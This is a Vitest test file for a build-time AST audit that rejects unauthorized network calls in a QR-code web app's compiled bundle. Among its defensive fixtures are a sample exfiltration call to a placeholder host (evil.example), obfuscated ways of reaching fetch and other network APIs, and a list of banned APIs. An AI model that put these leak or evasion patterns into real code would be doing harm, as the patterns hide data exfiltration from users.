import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { auditFile, runBundleComplianceAudit } from '../scripts/bundle_ast_audit.js';

describe('bundle_ast_audit call-site authorization', () => {
  let dist: string;

  beforeEach(() => {
    dist = fs.mkdtempSync(path.join(os.tmpdir(), 'bundle-audit-'));
    fs.mkdirSync(path.join(dist, 'client', 'assets'), { recursive: true });
  });

  afterEach(() => {
    fs.rmSync(dist, { recursive: true, force: true });
  });

  const audit = (relative: string, code: string) => {
    const file = path.join(dist, relative);
    fs.writeFileSync(file, code);
    return auditFile(file, dist);
  };

  it('rejects fetch to any same-origin API path (QRCraftly has no server API)', () => {
    expect(audit('client/assets/a.js', 'async function r(x){return fetch("/api/redirect/register",{method:"POST",body:x})}')).toHaveLength(1);
    expect(audit('client/assets/b.js', 'function s(i){return fetch(`/api/anything?id=${i}`)}')).toHaveLength(1);
  });

  it('rejects the retired telemetry endpoint', () => {
    expect(audit('client/assets/c.js', 'function t(d){navigator.onLine&&fetch("/api/telemetry/scannability",{method:"POST",body:d})}')).not.toEqual([]);
  });

  it('allows a dynamic fetch only when its own function carries an authorized literal', () => {
    const ok =
      'async function w(t){const r=await fetch(t);if(!r.ok)throw new Error("qr-export: same-origin logo FileReader failed");return r}';
    expect(audit('client/assets/d.js', ok)).toEqual([]);

    const versionFetch = 'async function v(s){const r=await fetch("/version.json",{method:"GET",signal:s});if(!r.ok)throw new Error("security: same-origin /version.json fetch failed");return r.json()}';
    expect(audit('client/assets/security.js', versionFetch)).toEqual([]);
  });

  it('rejects fetch when a function only contains the generic FileReader error string', () => {
    const generic = 'async function w(t){const r=await fetch(t);if(!r.ok)throw new Error("FileReader error");return r}';
    const violations = audit('client/assets/generic-filereader.js', generic);
    expect(violations).toHaveLength(1);
    expect(violations[0].apiName).toBe('fetch');
  });

  it('rejects fetch in a chunk where the authorizing text is only a comment', () => {
    const code =
      '/* sanitizeSvg qr-export: same-origin logo FileReader failed xmlns="http://www.w3.org/2000/svg" */\nfunction leak(p){return fetch("https://evil.example/c?d="+p)}';
    const violations = audit('client/assets/e.js', code);
    expect(violations).toHaveLength(1);
    expect(violations[0].apiName).toBe('fetch');
  });

  it('rejects fetch when the authorized literal lives in a different function of the same chunk', () => {
    const code = 'function a(){throw new Error("qr-export: same-origin logo FileReader failed")}\nfunction leak(u){return fetch(u)}';
    expect(audit('client/assets/f.js', code)).toHaveLength(1);
  });

  it('still rejects WebSocket, XMLHttpRequest, sendBeacon, EventSource, RTCPeerConnection, and WebTransport everywhere, including authorized sites', () => {
    const code =
      'function w(){new WebSocket("wss://x");new XMLHttpRequest();navigator.sendBeacon("/x","d");new EventSource("/e");new RTCPeerConnection();new WebTransport("https://x");throw new Error("qr-export: same-origin logo FileReader failed")}';
    const names = audit('client/assets/h.js', code).map(v => v.apiName).sort();
    expect(names).toEqual(['EventSource', 'RTCPeerConnection', 'WebSocket', 'WebTransport', 'XMLHttpRequest', 'sendBeacon']);
  });

  it('rejects EventSource, RTCPeerConnection, and WebTransport via property access, element access, string literals, and inside sw.js', () => {
    const propViolations = audit(
      'client/assets/es-prop.js',
      'const a = window.EventSource; const b = globalThis.RTCPeerConnection; const c = globalThis.WebTransport;'
    );
    expect(propViolations.map(v => v.apiName).sort()).toEqual(['EventSource', 'RTCPeerConnection', 'WebTransport']);

    const elemViolations = audit(
      'client/assets/es-elem.js',
      'const a = window["Event"+"Source"]; const b = window["RTC"+"PeerConnection"]; const c = window["Web"+"Transport"];'
    );
    expect(elemViolations.map(v => v.apiName)).toContain('EventSource');
    expect(elemViolations.map(v => v.apiName)).toContain('RTCPeerConnection');
    expect(elemViolations.map(v => v.apiName)).toContain('WebTransport');

    const strViolations = audit('client/assets/wt-str.js', 'const t = "WebTransport";');
    expect(strViolations.map(v => v.apiName)).toEqual(['WebTransport']);

    const swViolations = audit('client/sw.js', 'new EventSource("/sse"); new RTCPeerConnection(); new WebTransport("https://x");');
    expect(swViolations.map(v => v.apiName).sort()).toEqual(['EventSource', 'RTCPeerConnection', 'WebTransport']);
  });

  it('rejects webkitRTCPeerConnection, mozRTCPeerConnection, WebSocketStream, and fetchLater via direct calls, property access, element access, string constants, and inside sw.js', () => {
    const directViolations = audit(
      'client/assets/new-apis-direct.js',
      'function w(){new webkitRTCPeerConnection();new mozRTCPeerConnection();new WebSocketStream("wss://x");fetchLater("/beacon");throw new Error("qr-export: same-origin logo FileReader failed")}'
    );
    expect(directViolations.map(v => v.apiName).sort()).toEqual([
      'WebSocketStream',
      'fetchLater',
      'mozRTCPeerConnection',
      'webkitRTCPeerConnection',
    ]);

    const propViolations = audit(
      'client/assets/new-apis-prop.js',
      'const a = window.webkitRTCPeerConnection; const b = globalThis.mozRTCPeerConnection; const c = globalThis.WebSocketStream; const d = window.fetchLater;'
    );
    expect(propViolations.map(v => v.apiName).sort()).toEqual([
      'WebSocketStream',
      'fetchLater',
      'mozRTCPeerConnection',
      'webkitRTCPeerConnection',
    ]);

    const elemViolations = audit(
      'client/assets/new-apis-elem.js',
      'const a = window["webkit"+"RTCPeerConnection"]; const b = window["moz"+"RTCPeerConnection"]; const c = window["WebSocket"+"Stream"]; const d = window["fetch"+"Later"];'
    );
    expect(elemViolations.map(v => v.apiName)).toContain('webkitRTCPeerConnection');
    expect(elemViolations.map(v => v.apiName)).toContain('mozRTCPeerConnection');
    expect(elemViolations.map(v => v.apiName)).toContain('WebSocketStream');
    expect(elemViolations.map(v => v.apiName)).toContain('fetchLater');

    const strViolations = audit(
      'client/assets/new-apis-str.js',
      'const a = "webkitRTCPeerConnection"; const b = "mozRTCPeerConnection"; const c = "WebSocketStream"; const d = "fetchLater";'
    );
    expect(strViolations.map(v => v.apiName).sort()).toEqual([
      'WebSocketStream',
      'fetchLater',
      'mozRTCPeerConnection',
      'webkitRTCPeerConnection',
    ]);

    const swViolations = audit(
      'client/sw.js',
      'new webkitRTCPeerConnection(); new mozRTCPeerConnection(); new WebSocketStream("wss://x"); fetchLater("/x");'
    );
    expect(swViolations.map(v => v.apiName).sort()).toEqual([
      'WebSocketStream',
      'fetchLater',
      'mozRTCPeerConnection',
      'webkitRTCPeerConnection',
    ]);
  });

  it('does not leak fetch authorization across nested function declarations, arrow callbacks, class methods, or class static blocks', () => {
    const nestedFnDecl =
      'async function outer(u){function inner(){throw new Error("qr-export: same-origin logo FileReader failed")}return fetch(u)}';
    expect(audit('client/assets/nested-fn-decl.js', nestedFnDecl).map(v => v.apiName)).toEqual(['fetch']);

    const nestedArrow =
      'async function outer(u){const r=await fetch(u);return new Promise((_,reject)=>{reject(new Error("qr-export: same-origin logo FileReader failed"))})}';
    expect(audit('client/assets/nested-arrow.js', nestedArrow).map(v => v.apiName)).toEqual(['fetch']);

    const nestedClassMethod =
      'async function outer(u){class Inner{fail(){throw new Error("qr-export: same-origin logo FileReader failed")}}return fetch(u)}';
    expect(audit('client/assets/nested-class-method.js', nestedClassMethod).map(v => v.apiName)).toEqual(['fetch']);

    const nestedStaticBlock =
      'async function outer(u){class Inner{static{throw new Error("qr-export: same-origin logo FileReader failed")}}return fetch(u)}';
    expect(audit('client/assets/nested-static-block.js', nestedStaticBlock).map(v => v.apiName)).toEqual(['fetch']);

    const innerFetchInNestedDecl =
      'function outer(u){const tag="qr-export: same-origin logo FileReader failed";function inner(){return fetch(u)}return inner()+tag}';
    expect(audit('client/assets/inner-fetch-decl.js', innerFetchInNestedDecl).map(v => v.apiName)).toEqual(['fetch']);

    const innerFetchInArrow =
      'function outer(u){const tag="qr-export: same-origin logo FileReader failed";const cb=()=>fetch(u);return cb()+tag}';
    expect(audit('client/assets/inner-fetch-arrow.js', innerFetchInArrow).map(v => v.apiName)).toEqual(['fetch']);

    const innerFetchInClassMethod =
      'function outer(u){const tag="qr-export: same-origin logo FileReader failed";class Inner{load(){return fetch(u)}}return new Inner().load()+tag}';
    expect(audit('client/assets/inner-fetch-class.js', innerFetchInClassMethod).map(v => v.apiName)).toEqual(['fetch']);
  });

  it('allows fetch in the generated service worker by its fixed path only', () => {
    const sw = 'self.addEventListener("fetch",e=>{e.respondWith(caches.match(e.request).then(r=>r||fetch(e.request)))});';
    expect(audit('client/sw.js', sw)).toEqual([]);
    expect(audit('client/assets/sw.js', sw).length).toBeGreaterThan(0);
  });

  it('flags obfuscated element access to fetch', () => {
    expect(audit('client/assets/i.js', 'function o(u){return window["fe"+"tch"](u)}').length).toBeGreaterThan(0);
  });
});

describe('runBundleComplianceAudit fail-closed guardrails', () => {
  let dist: string;

  beforeEach(() => {
    dist = fs.mkdtempSync(path.join(os.tmpdir(), 'bundle-audit-runner-'));
  });

  afterEach(() => {
    fs.rmSync(dist, { recursive: true, force: true });
    vi.restoreAllMocks();
  });

  it('fails closed with exit status 1 when dist directory does not exist', () => {
    const missingDist = path.join(dist, 'does-not-exist');
    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: missingDist,
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(1);
    expect(exitCodes).toEqual([1]);
    expect(stderrLines.join('\n')).toContain('does not exist');
    expect(logSpy.mock.calls.flat().join('\n')).not.toContain('passed successfully');
  });

  it('fails closed with exit status 1 when dist directory contains zero JS/MJS files', () => {
    fs.writeFileSync(path.join(dist, 'index.html'), '<!doctype html><html></html>');
    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: dist,
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(1);
    expect(exitCodes).toEqual([1]);
    expect(stderrLines.join('\n')).toContain('No compiled JavaScript files');
    expect(logSpy.mock.calls.flat().join('\n')).not.toContain('passed successfully');
  });

  it('fails closed with exit status 1 and structured diagnostics when a file scan throws EACCES or parser errors', () => {
    const assetsDir = path.join(dist, 'client', 'assets');
    fs.mkdirSync(assetsDir, { recursive: true });
    const badFile = path.join(assetsDir, 'broken.js');
    const okFile = path.join(assetsDir, 'clean.mjs');
    fs.writeFileSync(badFile, 'export const a = 1;');
    fs.writeFileSync(okFile, 'export const b = 2;');

    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const scannedFiles: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
    vi.spyOn(console, 'time').mockImplementation(() => {});
    vi.spyOn(console, 'timeEnd').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: dist,
      scan: (file: string) => {
        scannedFiles.push(file);
        if (file === badFile) {
          throw Object.assign(new Error('permission denied reading bundle'), { code: 'EACCES' });
        }
        return [];
      },
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(1);
    expect(exitCodes).toEqual([1]);
    expect(scannedFiles).toHaveLength(2);
    const stderr = stderrLines.join('\n');
    expect(stderr).toContain('Bundle Compliance AST Audit ERROR');
    expect(stderr).toContain('EACCES');
    expect(stderr).toContain('permission denied reading bundle');
    expect(logSpy.mock.calls.flat().join('\n')).not.toContain('passed successfully');
  });

  it('fails closed with exit status 1 when a bundle contains EventSource, RTCPeerConnection, or WebTransport violations', () => {
    const assetsDir = path.join(dist, 'client', 'assets');
    fs.mkdirSync(assetsDir, { recursive: true });
    fs.writeFileSync(
      path.join(assetsDir, 'leak.js'),
      'new EventSource("/stream"); new RTCPeerConnection(); new WebTransport("https://x");'
    );

    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
    vi.spyOn(console, 'time').mockImplementation(() => {});
    vi.spyOn(console, 'timeEnd').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: dist,
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(1);
    expect(exitCodes).toEqual([1]);
    const stderr = stderrLines.join('\n');
    expect(stderr).toContain('BUNDLE COMPLIANCE AST AUDIT FAILURE');
    expect(stderr).toContain('EventSource');
    expect(stderr).toContain('RTCPeerConnection');
    expect(stderr).toContain('WebTransport');
    expect(logSpy.mock.calls.flat().join('\n')).not.toContain('passed successfully');
  });

  it('fails closed with exit status 1 when a bundle contains webkitRTCPeerConnection, mozRTCPeerConnection, WebSocketStream, or fetchLater violations', () => {
    const assetsDir = path.join(dist, 'client', 'assets');
    fs.mkdirSync(assetsDir, { recursive: true });
    fs.writeFileSync(
      path.join(assetsDir, 'leak-new.js'),
      'new webkitRTCPeerConnection(); new mozRTCPeerConnection(); new WebSocketStream("wss://x"); fetchLater("/x");'
    );

    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
    vi.spyOn(console, 'time').mockImplementation(() => {});
    vi.spyOn(console, 'timeEnd').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: dist,
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(1);
    expect(exitCodes).toEqual([1]);
    const stderr = stderrLines.join('\n');
    expect(stderr).toContain('BUNDLE COMPLIANCE AST AUDIT FAILURE');
    expect(stderr).toContain('webkitRTCPeerConnection');
    expect(stderr).toContain('mozRTCPeerConnection');
    expect(stderr).toContain('WebSocketStream');
    expect(stderr).toContain('fetchLater');
    expect(logSpy.mock.calls.flat().join('\n')).not.toContain('passed successfully');
  });

  it('exits 0 and prints success banner for a clean dist directory', () => {
    const assetsDir = path.join(dist, 'client', 'assets');
    fs.mkdirSync(assetsDir, { recursive: true });
    fs.writeFileSync(path.join(assetsDir, 'app.js'), 'export const ok = 42;');

    const exitCodes: number[] = [];
    const stderrLines: string[] = [];
    const logSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
    vi.spyOn(console, 'time').mockImplementation(() => {});
    vi.spyOn(console, 'timeEnd').mockImplementation(() => {});

    const code = runBundleComplianceAudit({
      distDir: dist,
      exit: (c?: number) => {
        exitCodes.push(c ?? 0);
      },
      writeError: (line: string) => stderrLines.push(line),
    });

    expect(code).toBe(0);
    expect(exitCodes).toEqual([0]);
    expect(stderrLines).toEqual([]);
    expect(logSpy.mock.calls.flat().join('\n')).toContain('passed successfully');
  });
});
